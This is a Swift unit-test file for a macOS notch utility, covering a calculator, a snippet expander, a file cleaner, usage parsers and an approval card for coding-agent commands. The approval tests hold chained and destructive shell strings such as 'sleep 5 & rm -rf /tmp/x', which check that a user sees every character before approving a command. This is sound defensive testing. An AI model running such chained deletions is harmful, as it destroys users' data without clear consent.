    func testTheLongestTriggerAtTheEndWins() {
        let snippets = [Snippet(trigger: ";em", text: "short"), Snippet(trigger: ";email", text: "me@example.com"), Snippet(trigger: "x", text: "too short")]
        XCTAssertEqual(SnippetEngine.match(typed: "write to ;email", snippets: snippets)?.text, "me@example.com")
        XCTAssertEqual(SnippetEngine.match(typed: "hi ;em", snippets: snippets)?.text, "short")
        XCTAssertNil(SnippetEngine.match(typed: "wax", snippets: snippets))
        XCTAssertNil(SnippetEngine.match(typed: ";email ", snippets: snippets))
    }

    func testTypingBuildsUpAndCursorKeysStartOver() {
        var typed = ""
        for character in [";", "e", "m"] { typed = SnippetEngine.typed(typed, adding: character, isCommand: false) }
        XCTAssertEqual(typed, ";em")
        XCTAssertEqual(SnippetEngine.typed(typed, adding: "\u{7F}", isCommand: false), ";e")
        XCTAssertEqual(SnippetEngine.typed(typed, adding: "\u{F702}", isCommand: false), "")
        XCTAssertEqual(SnippetEngine.typed(typed, adding: "v", isCommand: true), "")
        XCTAssertEqual(SnippetEngine.typed(String(repeating: "a", count: 40), adding: "b", isCommand: false).count, 40)
    }

    func testPlaceholdersAreFilledIn() {
        let out = SnippetEngine.expand("Copied: {{clipboard}} on {{date}}", now: Date(timeIntervalSince1970: 0), clipboard: "abc", locale: Locale(identifier: "en_US"))
        XCTAssertTrue(out.hasPrefix("Copied: abc on "))
        XCTAssertFalse(out.contains("{{"))
        XCTAssertEqual(SnippetEngine.expand("plain"), "plain")
    }
}

final class QuitGuardTests: XCTestCase {
    func testATapDoesNothingAndAHoldQuitsOnce() {
        XCTAssertEqual(QuitGuard.decide(isRepeat: false, heldFor: 0, alreadyQuit: false), .swallow)
        XCTAssertEqual(QuitGuard.decide(isRepeat: true, heldFor: 0.2, alreadyQuit: false), .swallow)
        XCTAssertEqual(QuitGuard.decide(isRepeat: true, heldFor: 0.6, alreadyQuit: false), .quit)
        // Still holding after the app has quit must not close the next one too.
        XCTAssertEqual(QuitGuard.decide(isRepeat: true, heldFor: 0.9, alreadyQuit: true), .swallow)
    }
}

final class CleanupTests: XCTestCase {
    func testOnlyExactlyNamedFilesAreLeftovers() throws {
        let library = FileManager.default.temporaryDirectory.appendingPathComponent("gn-lib-\(UUID().uuidString)")
        defer { try? FileManager.default.removeItem(at: library) }
        let fm = FileManager.default
        for folder in ["Application Support/com.example.app", "Application Support/com.example.app2", "Application Support/Example", "Caches/com.example.app", "Caches/com.example", "Preferences", "Logs/Exam"] {
            try fm.createDirectory(at: library.appendingPathComponent(folder), withIntermediateDirectories: true)
        }
        try Data().write(to: library.appendingPathComponent("Preferences/com.example.app.plist"))
        try Data().write(to: library.appendingPathComponent("Preferences/com.example.app.helper.plist"))
        let found = Set(Cleanup.leftovers(bundleID: "com.example.app", appName: "Example", library: library).map { $0.url.path.replacingOccurrences(of: library.path + "/", with: "") })
        XCTAssertEqual(found, ["Application Support/com.example.app", "Application Support/Example", "Caches/com.example.app", "Preferences/com.example.app.plist"])
        // A very short app name is never used to match folders.
        XCTAssertFalse(Cleanup.leftovers(bundleID: "com.x.y", appName: "Exa", library: library).contains { $0.url.lastPathComponent == "Exa" })
    }

    func testSystemAppleAndOwnAppsAreRefused() {
        XCTAssertNotNil(Cleanup.refusal(appURL: URL(fileURLWithPath: "/System/Applications/Mail.app"), bundleID: "com.apple.mail"))
        XCTAssertNotNil(Cleanup.refusal(appURL: URL(fileURLWithPath: "/Applications/Safari.app"), bundleID: "com.apple.Safari"))
        XCTAssertNotNil(Cleanup.refusal(appURL: URL(fileURLWithPath: "/Applications/X.app"), bundleID: nil))
        XCTAssertNotNil(Cleanup.refusal(appURL: URL(fileURLWithPath: "/Applications/GoldenNotch.app"), bundleID: "com.me.notch", ownBundleID: "com.me.notch"))
        XCTAssertNil(Cleanup.refusal(appURL: URL(fileURLWithPath: "/Applications/Example.app"), bundleID: "com.example.app", ownBundleID: "com.me.notch"))
    }

    func testJunkLeavesAppleAndGoldenNotchAlone() throws {
        let library = FileManager.default.temporaryDirectory.appendingPathComponent("gn-lib-\(UUID().uuidString)")
        defer { try? FileManager.default.removeItem(at: library) }
        for folder in ["Caches/com.apple.Safari", "Caches/com.example.app", "Logs/GoldenNotch", "Logs/Example"] {
            try FileManager.default.createDirectory(at: library.appendingPathComponent(folder), withIntermediateDirectories: true)
        }
        try Data(count: 5000).write(to: library.appendingPathComponent("Caches/com.example.app/blob"))
        let names = Set(Cleanup.junk(library: library).map { $0.url.lastPathComponent })
        XCTAssertEqual(names, ["com.example.app", "Example"])
        XCTAssertGreaterThan(Cleanup.size(of: library.appendingPathComponent("Caches/com.example.app")), 0)
    }
}

final class GraphMathTests: XCTestCase {
    private func value(_ text: String, x: Double? = nil, ans: Double = 0, degrees: Bool = false, vars: [String: Double] = [:]) -> Double {
        GraphMath.evaluate(text, x: x, ans: ans, degrees: degrees, vars: vars) ?? .nan
    }

    func testOrderOfOperationsLikeAHandheld() {
        XCTAssertEqual(value("2+3*4"), 14)
        XCTAssertEqual(value("−2²"), -4)
        XCTAssertEqual(value("(-2)²"), 4)
        XCTAssertEqual(value("2^3^2"), 512)
        XCTAssertEqual(value("2^-1"), 0.5)
        XCTAssertEqual(value("10/4"), 2.5)
        XCTAssertEqual(value("1.5ᴇ3"), 1500)
        XCTAssertEqual(value("30/100*50/150*(1/100+1/150)"), 0.0016666667, accuracy: 1e-10)
    }

    func testThingsWrittenSideBySideAreMultiplied() {
        XCTAssertEqual(value("2X", x: 3), 6)
        XCTAssertEqual(value("3(4+1)"), 15)
        XCTAssertEqual(value("2π"), 2 * .pi, accuracy: 1e-12)
        XCTAssertEqual(value("2√(9)"), 6)
        XCTAssertEqual(value("X²−4", x: 3), 5)
        XCTAssertEqual(value("2Ans", ans: 7), 14)
        XCTAssertEqual(value("2AB", vars: ["A": 3, "B": 5]), 30)
    }

    func testFunctionsAnglesAndMissingBrackets() {
        XCTAssertEqual(value("sin(90", degrees: true), 1, accuracy: 1e-12)
        XCTAssertEqual(value("sin(π/2)"), 1, accuracy: 1e-12)
        XCTAssertEqual(value("sin⁻¹(1)", degrees: true), 90, accuracy: 1e-9)
        XCTAssertEqual(value("ln(e)"), 1, accuracy: 1e-12)
        XCTAssertEqual(value("log(1000)"), 3, accuracy: 1e-12)
        XCTAssertEqual(value("e^(2)"), M_E * M_E, accuracy: 1e-9)
        XCTAssertEqual(value("10^(3)"), 1000)
        XCTAssertEqual(value("abs(-3)+√(16"), 7)
        XCTAssertNil(GraphMath.evaluate("1/0"))
        XCTAssertNil(GraphMath.evaluate("2+"))
        XCTAssertNil(GraphMath.evaluate("√(-1)"))
        XCTAssertFalse(GraphMath.run("2+").understood)
        XCTAssertTrue(GraphMath.run("1/0").understood)
    }

    func testTheMathMenu() {
        XCTAssertEqual(value("5!"), 120)
        XCTAssertEqual(value("5 nCr 2"), 10)
        XCTAssertEqual(value("5 nPr 2"), 20)
        XCTAssertEqual(value("4⁻¹"), 0.25)
        XCTAssertEqual(value("2³"), 8)
        XCTAssertEqual(value("³√(27)"), 3, accuracy: 1e-12)
        XCTAssertEqual(value("round(3.14159,2)"), 3.14, accuracy: 1e-12)
        XCTAssertEqual(value("min(3,2)+max(3,2)"), 5)
        XCTAssertEqual(value("nDeriv(X²,X,3)"), 6, accuracy: 1e-6)
        XCTAssertEqual(value("fnInt(X²,X,0,3)"), 9, accuracy: 1e-6)
        XCTAssertEqual(GraphMath.fraction(0.75), "3/4")
        XCTAssertEqual(GraphMath.fraction(-1.0 / 3), "-1/3")
        XCTAssertEqual(GraphMath.fraction(Double.pi), GraphMath.format(Double.pi))
    }

    func testResultsAreShownLikeACalculator() {
        XCTAssertEqual(GraphMath.format(14), "14")
        XCTAssertEqual(GraphMath.format(2.5), "2.5")
        XCTAssertEqual(GraphMath.format(1.0 / 3), "0.3333333333")
        XCTAssertEqual(GraphMath.format(120000000000), "1.2ᴇ11")
        XCTAssertEqual(GraphMath.format(0.1 + 0.2), "0.3")
    }

    @MainActor
    func testKeysWorkLikeACalculator() {
        let model = GraphCalcModel()
        func press(_ keys: String...) { keys.forEach { model.press($0) } }
        press("2", "add", "3", "enter")
        XCTAssertEqual(model.history.last?.result, "5")
        // Starting with an operator carries on from the answer.
        press("mul", "4", "enter")
        XCTAssertEqual(model.history.last?.entry, "Ans*4")
        XCTAssertEqual(model.history.last?.result, "20")
        // 2nd then sin types the inverse; del removes it whole.
        press("2nd", "sin")
        XCTAssertEqual(model.entry.text, "sin⁻¹(")
        press("del")
        XCTAssertEqual(model.entry.text, "")
        // The cursor moves and typing goes in where it is.
        press("1", "2", "left", "3")
        XCTAssertEqual(model.entry.text, "132")
        press("clear")
        // Store to a letter, then use it.
        press("5", "sto", "alpha", "math", "enter")
        XCTAssertEqual(model.vars["A"], 5)
        press("alpha", "math", "mul", "2", "enter")
        XCTAssertEqual(model.history.last?.result, "10")
        // A fraction from the MATH menu, and the two kinds of error.
        press("3", "div", "4", "math", "1", "enter")
        XCTAssertEqual(model.history.last?.result, "3/4")
        press("2", "add", "enter")
        XCTAssertEqual(model.history.last?.result, "Syntax Error")
        press("1", "div", "0", "enter")
        XCTAssertEqual(model.history.last?.result, "Math Error")
        // 2nd enter brings the last entry back.
        press("2nd", "enter")
        XCTAssertEqual(model.entry.text, "1/0")
        press("clear")
        // Double-clicking an earlier answer puts it into the line where the cursor is.
        press("2", "add")
        model.paste("3/4")
        model.paste("Syntax Error")
        XCTAssertEqual(model.entry.text, "2+3/4")
        press("clear")
        // Keys this calculator doesn't have say so instead of doing nothing.
        press("stat")
        XCTAssertNotNil(model.message)
    }

    @MainActor
    func testGraphsTraceZoomAndCalculate() {
        let model = GraphCalcModel()
        func press(_ keys: String...) { keys.forEach { model.press($0) } }
        press("y=", "xtn", "sq", "sub", "4", "enter", "xtn")
        XCTAssertEqual(model.functions[0].text, "X²−4")
        XCTAssertEqual(model.functions[1].text, "X")
        press("trace")
        XCTAssertEqual(model.screen, .graph)
        XCTAssertEqual(model.value(of: 0, at: 3), 5)
        // CALC, zero: the crossing nearest the cursor.
        press("right", "2nd", "trace", "2")
        XCTAssertEqual(model.traceX, 2, accuracy: 1e-6)
        press("2nd", "trace", "3")
        XCTAssertEqual(model.traceX, 0, accuracy: 1e-4)
        press("2nd", "trace", "5")
        XCTAssertEqual(model.value(of: 0, at: model.traceX) ?? 0, model.traceX, accuracy: 1e-6)
        // Zoom In closes in four times, ZStandard puts it back.
        press("zoom", "2")
        XCTAssertEqual(model.bounds.xmax - model.bounds.xmin, 5, accuracy: 1e-6)
        press("zoom", "6")
        XCTAssertEqual(model.bounds.xmax, 10)
        press("2nd", "graph")
        XCTAssertEqual(model.screen, .table)
    }
}

@MainActor
final class EarlySpeechTests: XCTestCase {
    func testOnlyWholeSentencesAreReadWhileTheAnswerArrives() {
        XCTAssertNil(BuddyController.readyToSpeak("Sure. Open the", after: 0)?.text)
        XCTAssertNil(BuddyController.readyToSpeak("Open the File menu and choose Export", after: 0)?.text)
        let first = BuddyController.readyToSpeak("Open the File menu and choose Export. Then pick", after: 0)
        XCTAssertEqual(first?.text, "Open the File menu and choose Export.")
        // A decimal point or the very last character isn't treated as the end of a sentence.
        XCTAssertNil(BuddyController.readyToSpeak("The file is about 3. 5 megabytes in size right now", after: 0)?.text)
        XCTAssertNil(BuddyController.readyToSpeak("Open the File menu and choose Export.", after: 0)?.text)
        let next = BuddyController.readyToSpeak("Open the File menu and choose Export. Then pick PDF from the list. Done", after: first?.consumed ?? 0)
        XCTAssertEqual(next?.text, "Then pick PDF from the list.")
        XCTAssertEqual(BuddyController.textBeforeTags("Click Save. [POINT:el:3:Save] Then"), "Click Save. ")
    }

    func testTheRestIsSaidOnceAtTheEnd() {
        XCTAssertEqual(BuddyController.notYetSpoken("One two.  Three four.", spoken: "One two."), "Three four.")
        XCTAssertEqual(BuddyController.notYetSpoken("One two.", spoken: "One two."), "")
        XCTAssertEqual(BuddyController.notYetSpoken("Click Save.", spoken: "First open it. Click Save."), "")
        XCTAssertEqual(BuddyController.notYetSpoken("One two.", spoken: ""), "One two.")
        XCTAssertEqual(BuddyController.notYetSpoken("Something else.", spoken: "One two."), "Something else.")
    }
}

@MainActor
final class PointerRingTests: XCTestCase {
    func testTheCircleFitsTheControlOrFallsBackToARing() {
        let button = CGRect(x: 100, y: 200, width: 80, height: 24)
        XCTAssertEqual(PointerOverlay.ring(around: button, target: CGPoint(x: 140, y: 212)), CGRect(x: 93, y: 193, width: 94, height: 38))
        let spot = PointerOverlay.ring(around: nil, target: CGPoint(x: 50, y: 60))
        XCTAssertEqual(spot, CGRect(x: 24, y: 34, width: 52, height: 52))
        // A whole pane is too big to circle; ring the spot instead.
        XCTAssertEqual(PointerOverlay.ring(around: CGRect(x: 0, y: 0, width: 1200, height: 800), target: CGPoint(x: 50, y: 60)), spot)
    }
}

@MainActor
final class ModifierChordTests: XCTestCase {
    func testAddingCommandToTheTalkKeysIsADifferentShortcutNotAQuestion() {
        let talk: CGEventFlags = [.maskControl, .maskAlternate]
        XCTAssertTrue(ModifierHold.isDifferentChord([.maskControl, .maskAlternate, .maskCommand], keys: talk))
        XCTAssertFalse(ModifierHold.isDifferentChord([.maskControl], keys: talk))
        XCTAssertFalse(ModifierHold.isDifferentChord([], keys: talk))
        XCTAssertFalse(ModifierHold.isDifferentChord(talk, keys: talk))
    }
}

final class TypeAheadTests: XCTestCase {
    func testSuggestionsOnlyAtTheEndOfALineWithEnoughToGoOn() {
        XCTAssertTrue(TypeAheadEngine.shouldSuggest(before: "Thanks for the update, I will", after: ""))
        XCTAssertTrue(TypeAheadEngine.shouldSuggest(before: "Thanks for the update, I will", after: "\nBest, V"))
        XCTAssertFalse(TypeAheadEngine.shouldSuggest(before: "Thanks for the", after: " update"))
        XCTAssertFalse(TypeAheadEngine.shouldSuggest(before: "Hi", after: ""))
        XCTAssertFalse(TypeAheadEngine.shouldSuggest(before: "Thanks for the update.\n", after: ""))
    }

    func testRepliesAreTidiedBeforeTheyAreShown() {
        XCTAssertEqual(TypeAheadEngine.clean(" get back to you tomorrow.\nMore", before: "I will"), " get back to you tomorrow.")
        XCTAssertEqual(TypeAheadEngine.clean(" get back", before: "I will "), "get back")
        XCTAssertEqual(TypeAheadEngine.clean("\"see you then\"", before: "Great, "), "see you then")
        XCTAssertEqual(TypeAheadEngine.clean("I will get back to you", before: "Thanks, I will"), " get back to you")
        let body = TypeAheadEngine.body(before: "Hello there", app: "Mail")
        XCTAssertEqual(body["model"] as? String, "claude-haiku-5-5")
        XCTAssertEqual(TypeAheadEngine.text(fromResponse: Data(#"{"content":[{"type":"text","text":" world"}]}"#.utf8)), " world")
        XCTAssertEqual(TypeAheadEngine.text(fromResponse: Data(#"{"content":[{"type":"text","text":"-"}]}"#.utf8)), "")
    }
}

final class HeatWordTests: XCTestCase {
    func testAWarmCaseIsNotCalledCool() {
        XCTAssertEqual(SystemStats.thermalWord(.nominal, batteryCelsius: 29), "Cool")
        XCTAssertEqual(SystemStats.thermalWord(.nominal, batteryCelsius: 33), "Normal")
        XCTAssertEqual(SystemStats.thermalWord(.nominal, batteryCelsius: 38), "Warm")
        XCTAssertEqual(SystemStats.thermalWord(.nominal, batteryCelsius: 43), "Hot")
        XCTAssertEqual(SystemStats.thermalWord(.nominal), "Normal")
        XCTAssertEqual(SystemStats.thermalWord(.serious, batteryCelsius: 30), "Hot")
    }
}

final class TopBarFitTests: XCTestCase {
    private let pages: [NotchTab] = [.home, .shelf, .screenshots, .music, .calendar, .notes, .todos, .clipboard, .timer, .controls, .system, .mirror, .buddy]

    func testControlsAndSystemGetIconsOnAStandardPanel() {
        for status: CGFloat in [150, 200, 230] {
            let fit = TopBar.fit(pages, side: 290, statusWidth: status)
            let split = TopBar.quickSplit(pages, side: 290, statusWidth: status, current: .home, width: fit.width, gap: fit.gap)
            let shown = split.left + split.right
            XCTAssertTrue(shown.contains(.controls) && shown.contains(.system), "status \(status): \(shown)")
            XCTAssertGreaterThanOrEqual(fit.width, 20)
        }
    }

    func testRoomyBarKeepsFullSizeIcons() {
        XCTAssertEqual(TopBar.fit(pages, side: 400, statusWidth: 120).width, TopBar.quickWidth)
    }
}

final class CommandLookTests: XCTestCase {
    /// You approve what you see, so nothing may be added, left out or changed.
    func testNotACharacterIsChanged() {
        for command in [
            "swift build -c release && ./scripts/make-dmg.sh", "git status", "echo \"a && b\"; ls | grep x || true", "FOO=1 BAR=/x npm run build 2>&1 | tee out.log",
            "for f in *.txt; do echo $f; done", "cat <<EOF\nhi && x\nEOF", "x=$(ls | wc -l) && echo $x", "echo it\\'s | cat; rm -rf 'a;b'", "cmd >| file",
            "sleep 5 & rm -rf /tmp/x", "case $x in a) echo 1;; esac", "", "a|&b", "  two  spaces ", "&&", "'never closed && x",
        ] {
            let pieces = CommandLook.pieces(command)
            XCTAssertEqual(pieces.filter { $0.role != .lineBreak }.map(\.text).joined(), command)
            XCTAssertEqual(String(CommandLook.styled(command, size: 12, inOneLine: true).characters), command)
        }
    }

    func testEachCommandStartsOnItsOwnLine() {
        XCTAssertEqual(CommandLook.text("swift build && ./run.sh | tee log"), "swift build && \n./run.sh | \ntee log")
        XCTAssertEqual(CommandLook.text("echo \"a && b\""), "echo \"a && b\"", "not inside quotes")
        XCTAssertEqual(CommandLook.text("x=$(ls | wc -l)"), "x=$(ls | wc -l)", "nor inside another command")
        XCTAssertEqual(CommandLook.text("make 2>&1"), "make 2>&1")
        XCTAssertEqual(CommandLook.text("cat <&3"), "cat <&3")
        XCTAssertEqual(CommandLook.text("echo $'it\\'s' && ls"), "echo $'it\\'s' && \nls")
        XCTAssertEqual(CommandLook.pieces("A=1 npm test && rm x").filter { $0.role == .program }.map(\.text), ["npm", "rm"])
    }

    /// The closed notch has one line: a second one would be hidden, and could still be allowed from the keyboard.
    func testTheClosedNotchHidesNothing() {
        XCTAssertFalse(String(CommandLook.styled("sleep 5 & rm -rf /tmp/x", size: 11.5, inOneLine: true).characters).contains("\n"))
    }

    func testKeysAndWhatTheyDo() {
        let pairs = KeyCaps.pairs("⌃⌥⌘Y Show all   ⌃⌥⌘N Deny")
        XCTAssertEqual(pairs.map(\.keys), ["⌃⌥⌘Y", "⌃⌥⌘N"])
        XCTAssertEqual(pairs.map(\.does), ["Show all", "Deny"])
    }
}

@MainActor
final class RoomyPanelTests: XCTestCase {
    func testOnlySectionsWithMoreToShowGrow() {
        let usual = NotchViewModel.contentHeight
        XCTAssertEqual(NotchViewModel.contentHeight(for: .buddy, roomy: []), usual)
        XCTAssertGreaterThan(NotchViewModel.contentHeight(for: .buddy, roomy: [.buddy]), usual)
        XCTAssertGreaterThan(NotchViewModel.contentHeight(for: .agents, roomy: [.agents]), usual)
        XCTAssertEqual(NotchViewModel.contentHeight(for: .home, roomy: [.buddy, .agents]), usual)
    }

    func testAndOnlyAsMuchAsTheyNeed() {
        let usual = NotchViewModel.contentHeight
        XCTAssertEqual(NotchViewModel.contentHeight(for: .buddy, roomy: [.buddy], fitted: [.buddy: 244]), 244)
        XCTAssertEqual(NotchViewModel.contentHeight(for: .buddy, roomy: [.buddy], fitted: [.buddy: 90]), usual, "never less than the other sections")
        XCTAssertEqual(NotchViewModel.contentHeight(for: .agents, roomy: [.agents], fitted: [.agents: 900]), 320, "nor half the screen")
        XCTAssertEqual(NotchViewModel.contentHeight(for: .buddy, roomy: [], fitted: [.buddy: 244]), usual)

        func request(_ detail: String) -> AgentCenter.Request {
            .init(sessionID: "s", project: "p", tool: "Bash", detail: detail, receivedAt: Date(), respond: { _ in })
        }
        let short = RequestCard.height(for: request("git status"), width: 800, hasSessions: false)
        let chain = RequestCard.height(for: request("swift build && ./run.sh && echo done"), width: 800, hasSessions: false)
        let long = RequestCard.height(for: request(String(repeating: "word ", count: 4_000)), width: 800, hasSessions: true)
        XCTAssertLessThan(short, usual)
        XCTAssertEqual(chain - short, 34, accuracy: 5, "each command has its own line")
        // What the panel opens with is what the card then really takes.
        let agents = AgentCenter()
        let now = Date()
        for detail in ["git status", "swift build && ./run.sh && echo done", String(repeating: "a/long/path/to/some/file.swift ", count: 12), String(repeating: "word ", count: 4_000)] {
            agents.preview(sessions: [.init(id: "s", project: "p", folder: "~/p", state: .waiting, updatedAt: now, terminal: "com.apple.Terminal")], request: (tool: "Bash", detail: detail))
            let card = NSHostingView(rootView: RequestCard(request: agents.requests[0], more: 0, agents: agents).frame(width: 736).fixedSize(horizontal: false, vertical: true))
            let real = card.fittingSize.height + NotchViewModel.contentMargins
            XCTAssertEqual(RequestCard.height(for: agents.requests[0], width: 800, hasSessions: false), real, accuracy: 6, detail.prefix(20).description)
        }
        XCTAssertLessThanOrEqual(long, 320, "the rest scrolls")
    }

    func testSpokenAnswersLeaveTheNotchClosed() {
        XCTAssertTrue(NotchViewModel.answerStaysQuiet(speaks: true, beside: false))
        XCTAssertTrue(NotchViewModel.answerStaysQuiet(speaks: false, beside: true))
        XCTAssertFalse(NotchViewModel.answerStaysQuiet(speaks: false, beside: false))
    }
}

@MainActor
final class EnergyLogTests: XCTestCase {
    func testCostBetweenTwoReadings() {
        let old = EnergyLog.Reading(cpuSeconds: 10, wakeups: 1000, energyJoules: 5, memoryMB: 50)
        let new = EnergyLog.Reading(cpuSeconds: 13, wakeups: 7000, energyJoules: 8, memoryMB: 52)
        let cost = EnergyLog.cost(from: old, to: new, seconds: 60)
        XCTAssertEqual(cost?.cpuPercent ?? 0, 5, accuracy: 0.001)
        XCTAssertEqual(cost?.wakeupsPerSecond ?? 0, 100, accuracy: 0.001)
        XCTAssertEqual(cost?.milliwatts ?? 0, 50, accuracy: 0.001)
        XCTAssertEqual(cost?.isHeavy, true)
    }

    func testQuietMinuteIsNotHeavyAndCountersNeverGoBackwards() {
        let old = EnergyLog.Reading(cpuSeconds: 10, wakeups: 1000, energyJoules: 5, memoryMB: 50)
        let quiet = EnergyLog.Reading(cpuSeconds: 10.3, wakeups: 1600, energyJoules: 5.1, memoryMB: 50)
        XCTAssertEqual(EnergyLog.cost(from: old, to: quiet, seconds: 60)?.isHeavy, false)
        XCTAssertNil(EnergyLog.cost(from: quiet, to: old, seconds: 60))
    }

    func testReadsThisProcess() {
        let reading = EnergyLog.read()
        XCTAssertNotNil(reading)
        XCTAssertGreaterThan(reading?.memoryMB ?? 0, 1)
    }
}

final class CodexUsageTests: XCTestCase {
    private func line(_ time: String, input: Int, cached: Int, output: Int, used: Double? = nil, resets: Double = 4_000_000_000) -> String {
        let rates = used.map { "{\"primary\":{\"used_percent\":\($0),\"window_minutes\":10080,\"resets_at\":\(resets)},\"secondary\":null,\"plan_type\":\"plus\"}" } ?? "null"
        return "{\"timestamp\":\"\(time)\",\"type\":\"event_msg\",\"payload\":{\"type\":\"token_count\",\"info\":{\"total_token_usage\":{\"input_tokens\":\(input),\"cached_input_tokens\":\(cached),\"output_tokens\":\(output)}},\"rate_limits\":\(rates)}}"
    }

    func testReadsTokenCountsAndLimitsAndSkipsOtherLines() {
        let text = ["{\"type\":\"message\",\"payload\":{\"text\":\"token_count is a word here\"}}",
                    line("2026-12-06T00:07:18.328Z", input: 1000, cached: 400, output: 61, used: 4.0)].joined(separator: "\n")
        let events = CodexUsage.events(in: text)
        XCTAssertEqual(events.count, 1)
        XCTAssertEqual(events.first?.total, 661)
        XCTAssertEqual(events.first?.limits?.list.first?.used ?? 0, 0.04, accuracy: 0.0001)
        XCTAssertEqual(events.first?.limits?.list.first?.label, "Week")
        XCTAssertEqual(events.first?.limits?.plan, "plus")
    }

    func testRunningTotalsBecomeDailyAmounts() {
        var calendar = Calendar(identifier: .gregorian)
        calendar.timeZone = TimeZone(identifier: "UTC")!
        let now = ISO8601DateFormatter().date(from: "2026-12-06T12:00:00Z")!
        let session = CodexUsage.events(in: [
            line("2026-12-05T10:00:00.000Z", input: 100, cached: 0, output: 50),
            line("2026-12-05T10:05:00.000Z", input: 100, cached: 0, output: 50),
            line("2026-12-06T09:00:00.000Z", input: 300, cached: 0, output: 150, used: 12),
        ].joined(separator: "\n"))
        let summary = CodexUsage.summarize([session], now: now, calendar: calendar)
        XCTAssertEqual(summary.days.count, 7)
        XCTAssertEqual(summary.days[5].tokens, 150)
        XCTAssertEqual(summary.days[5].replies, 1, "A repeated total adds nothing")
        XCTAssertEqual(summary.days[6].tokens, 300)
        XCTAssertEqual(summary.limits?.list.first?.used ?? 0, 0.12, accuracy: 0.0001)
    }

    func testALimitPastItsResetIsEmptyAgain() {
        let now = ISO8601DateFormatter().date(from: "2026-12-06T12:00:00Z")!
        let session = CodexUsage.events(in: line("2026-12-01T09:00:00.000Z", input: 10, cached: 0, output: 5, used: 80, resets: now.timeIntervalSince1970 - 60))
        XCTAssertEqual(CodexUsage.summarize([session], now: now).limits?.list.first?.used, 0)
    }

    func testResetWording() {
        let now = Date(timeIntervalSince1970: 1_000_000)
        XCTAssertEqual(UsageSummary.resetText(now.addingTimeInterval(2 * 3600 + 14 * 60), now: now), "resets in 2h 14m")
        XCTAssertEqual(UsageSummary.resetText(now.addingTimeInterval(3 * 86400 + 4 * 3600), now: now), "resets in 3d 4h")
        XCTAssertEqual(UsageSummary.resetText(now.addingTimeInterval(12 * 60), now: now), "resets in 12m")
        XCTAssertNil(UsageSummary.resetText(nil, now: now))
    }
}

@MainActor
final class ControlBlockerTests: XCTestCase {
    func testNamesTheOneThingThatIsMissing() {
        XCTAssertNil(BuddyController.controlBlocker(enabled: true, circled: false, accessibility: true))
        XCTAssertTrue(BuddyController.controlBlocker(enabled: true, circled: false, accessibility: false)?.contains("Accessibility") ?? false)
        XCTAssertTrue(BuddyController.controlBlocker(enabled: false, circled: false, accessibility: true)?.contains("turned off") ?? false)
        XCTAssertFalse(BuddyController.controlBlocker(enabled: true, circled: false, accessibility: false)?.contains("Screen Recording") ?? true)
    }
}

@MainActor
final class GhostCursorTests: XCTestCase {
    func testWindowSitsWithTheArrowTipOnThePoint() {
        // Core Graphics counts down from the top of the main display; AppKit counts up from its bottom.
        let frame = GhostCursor.frame(tipAt: CGPoint(x: 200, y: 100), primaryHeight: 1000)
        XCTAssertEqual(frame.minX, 195)
        XCTAssertEqual(frame.maxY, 904)
    }
}

final class ModelPickTests: XCTestCase {
    func testQuickQuestionsUseTheCheapModelAndHarderOnesTheCapableOne() {
        XCTAssertEqual(ClaudeAPI.pick(for: "What is this button?"), ClaudeAPI.cheapModel)
        XCTAssertEqual(ClaudeAPI.pick(for: "Where do I change the font"), ClaudeAPI.cheapModel)
        XCTAssertEqual(ClaudeAPI.pick(for: "Why is this build failing?"), ClaudeAPI.capableModel)
        XCTAssertEqual(ClaudeAPI.pick(for: "Fix the error in my terminal"), ClaudeAPI.capableModel)
        XCTAssertEqual(ClaudeAPI.pick(for: Array(repeating: "word", count: 31).joined(separator: " ")), ClaudeAPI.capableModel)
    }

    func testAutomaticNeverPicksOpusAndAChosenModelIsKept() {
        XCTAssertEqual(ClaudeAPI.resolve("claude-opus-5-5", question: "hi"), "claude-opus-5-5")
        XCTAssertEqual(ClaudeAPI.resolve(ClaudeAPI.autoModel, question: "hi"), ClaudeAPI.cheapModel)
        XCTAssertEqual(ClaudeAPI.controlModel(ClaudeAPI.autoModel), ClaudeAPI.capableModel)
        XCTAssertEqual(ClaudeAPI.controlModel("claude-haiku-5-5"), "claude-haiku-5-5")
    }

    func testReadsTokenCountsFromTheStream() {
        let start = ClaudeAPI.usage(line: #"data: {"type":"message_start","message":{"usage":{"input_tokens":120,"cache_read_input_tokens":4000,"cache_creation_input_tokens":0,"output_tokens":1}}}"#)
        XCTAssertEqual(start?.sent, 4120)
        XCTAssertEqual(start?.cached, 4000)
        let end = ClaudeAPI.usage(line: #"data: {"type":"message_delta","delta":{"stop_reason":"end_turn"},"usage":{"output_tokens":212}}"#)
        XCTAssertEqual(end?.written, 212)
        XCTAssertNil(ClaudeAPI.usage(line: #"data: {"type":"content_block_delta","delta":{"type":"text_delta","text":"usage"}}"#))
    }
}

@MainActor
final class CalcClipboardTests: XCTestCase {
    func testPastedNumbersAndExpressionsAreRewrittenForTheCalculator() {
        XCTAssertEqual(GraphCalcModel.fromClipboard(" $1,234.50 "), "1234.50")
        XCTAssertEqual(GraphCalcModel.fromClipboard("3 × (4 - 1) ÷ 2"), "3*(4−1)/2")
        XCTAssertEqual(GraphCalcModel.fromClipboard("-5 + 2**3"), "-5+2^3")
        XCTAssertEqual(GraphCalcModel.fromClipboard("sqrt(16) * pi"), "√(16)*π")
        XCTAssertEqual(GraphCalcModel.fromClipboard("1.5e-3"), "1.5ᴇ-3")
        XCTAssertEqual(GraphCalcModel.fromClipboard("max(1,2)"), "max(1,2)")
        XCTAssertEqual(GraphCalcModel.fromClipboard("12\n34"), "12")
    }

    func testPastedExpressionWorksOut() {
        let pasted = GraphCalcModel.fromClipboard("3 × (4 - 1) ÷ 2")
        XCTAssertEqual(GraphMath.evaluate(pasted, x: 0, ans: 0, degrees: false, vars: [:]) ?? .nan, 4.5, accuracy: 1e-9)
        XCTAssertEqual(GraphMath.evaluate(GraphCalcModel.fromClipboard("-5 + 2**3"), x: 0, ans: 0, degrees: false, vars: [:]) ?? .nan, 3, accuracy: 1e-9)
    }

    func testCopiedAnswersUseAPlainMinusAndExponent() {
        XCTAssertEqual(GraphCalcModel.plain("−2.5ᴇ−7"), "-2.5e-7")
    }
}
